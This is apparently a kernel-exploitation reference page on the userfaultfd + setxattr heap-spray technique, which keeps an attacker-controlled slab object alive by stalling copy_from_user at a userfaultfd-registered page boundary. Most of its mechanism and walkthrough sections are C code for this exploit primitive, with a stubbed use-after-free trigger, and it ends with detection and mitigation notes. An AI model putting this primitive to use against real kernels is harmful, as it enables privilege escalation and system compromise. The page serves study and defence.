# userfaultfd + setxattr race

> Span a `setxattr()` buffer across a userfaultfd-backed page boundary so the kernel allocates an attacker-controlled object, then blocks forever inside `copy_from_user` — keeping the object alive in the slab for as long as the exploit needs.

## Mechanism

`setxattr(2)` is one of the cleanest "elastic object" allocators in the kernel. Its handler does, in essence:

```c
kvalue = kvmalloc(size, GFP_KERNEL);     /* [1] attacker controls size  */
if (copy_from_user(kvalue, value, size)) /* [2] attacker controls bytes */
        ...
/* xattr handler runs ... */
kvfree(kvalue);                          /* [3] freed before syscall returns */
```

Steps [1] and [2] give a fully attacker-controlled buffer of any size with no uncontrolled header — perfect for spraying tiny objects (8–16 bytes) where the first bytes must be a fake pointer. The problem is step [3]: the buffer is freed before `setxattr` returns, so on its own it cannot persist through a use-after-free reclaim.

!!! note
    The trick: place the `value` buffer so it straddles two pages, where the **second page is registered with userfaultfd** as a missing fault. `copy_from_user` copies the first page's bytes into `kvalue`, then faults reading the second page. The kernel parks the thread at the fault — *after the allocation in [1], before the free in [3]*. The object is now pinned in the slab, holding attacker-controlled contents, until userspace resolves the fault with `UFFDIO_COPY`. See [userfaultfd exploitation](userfaultfd-exploitation.md) for the general stall primitive.

This is Vitaly Nikolenko's "universal heap spray": it satisfies all three spray conditions simultaneously — controlled size, fully controlled content (no header), and controlled lifetime.

## Walkthrough

Map two adjacent pages, register only the *second* as missing-fault, and write the payload so it ends right at the page boundary:

```c
size_t ps = sysconf(_SC_PAGESIZE);
char *area = mmap(NULL, 2 * ps, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
char *page1 = area, *page2 = area + ps;

/* register page2 with userfaultfd (see uffd setup) */
struct uffdio_register reg = {
        .range = { .start = (unsigned long)page2, .len = ps },
        .mode  = UFFDIO_REGISTER_MODE_MISSING,
};
ioctl(uffd, UFFDIO_REGISTER, &reg);

/* payload of size N sits at the END of page1 and spills into page2 */
size_t N = 0x20;                         /* target kmalloc-32 object */
char *payload = page2 - N;               /* first (N - k) bytes in page1 */
build_fake_object(payload, N);           /* e.g. fake ptr at offset 0  */
```

Fire `setxattr` with the boundary-spanning buffer. The thread allocates, copies the first part, then faults on `page2` and blocks:

```c
/* this call does NOT return until the uffd handler runs UFFDIO_COPY */
setxattr("/tmp/target", "user.spray", payload, N, XATTR_CREATE);
```

While the thread is frozen, the freshly-allocated `user.spray` object remains live. Trigger the UAF / reclaim from another thread now:

```c
/* in a sibling thread, while setxattr is parked: */
trigger_uaf_reclaim();   /* dangling pointer now overlaps the setxattr buffer */
```

When finished, release the fault so the kernel cleans up:

```c
struct uffdio_copy cp = { .dst = (unsigned long)page2,
                          .src = (unsigned long)src, .len = ps };
ioctl(uffd, UFFDIO_COPY, &cp);   /* copy_from_user completes -> kvfree -> setxattr returns */
```

Expected: with the handler holding the fault, the sprayed `setxattr` object stays allocated for the entire window — verified in Nikolenko's writeup against a 16-byte DCCP UAF target (8-byte function pointer at offset 0) and a 56-byte IrDA object. Without the userfaultfd stall the object would be freed instantly and the reclaim would miss.

??? example "Why one page only is registered"
    Registering only the second page lets the first `copy_from_user` bytes land normally; the fault occurs precisely at the page boundary so the kernel is guaranteed to be *inside* the copy (post-alloc) when it stalls.

## Detection

The combination is distinctive: an unprivileged process that creates a `userfaultfd`, `mmap`s an anonymous region, registers it, and then issues `setxattr` (or `listxattr`/`add_key`/`msgsnd`) with a buffer ending exactly at a registered page boundary. Auditing `userfaultfd` + xattr syscall pairs catches it.

## Mitigation

- `sysctl vm.unprivileged_userfaultfd=0` (default on modern kernels) removes the kernel-mode fault stall for unprivileged users — the core enabler. Where uffd is unavailable, attackers fall back to [FUSE-based exploitation](fuse-based-exploitation.md).
- `CONFIG_HARDENED_USERCOPY`, `RANDOM_KMALLOC_CACHES`, and `SLAB_FREELIST_RANDOM` reduce the reliability of the subsequent reclaim.

## References

- [Linux Kernel universal heap spray — Vitaly Nikolenko (Duasynt)](https://duasynt.com/blog/linux-kernel-heap-spray)
- [Universal heap spraying strategy — userfaultfd + setxattr (ETenal)](https://etenal.me/archives/1336)
- [Control over userfaultfd kernel-fault handling — LWN.net](https://lwn.net/Articles/835373/)
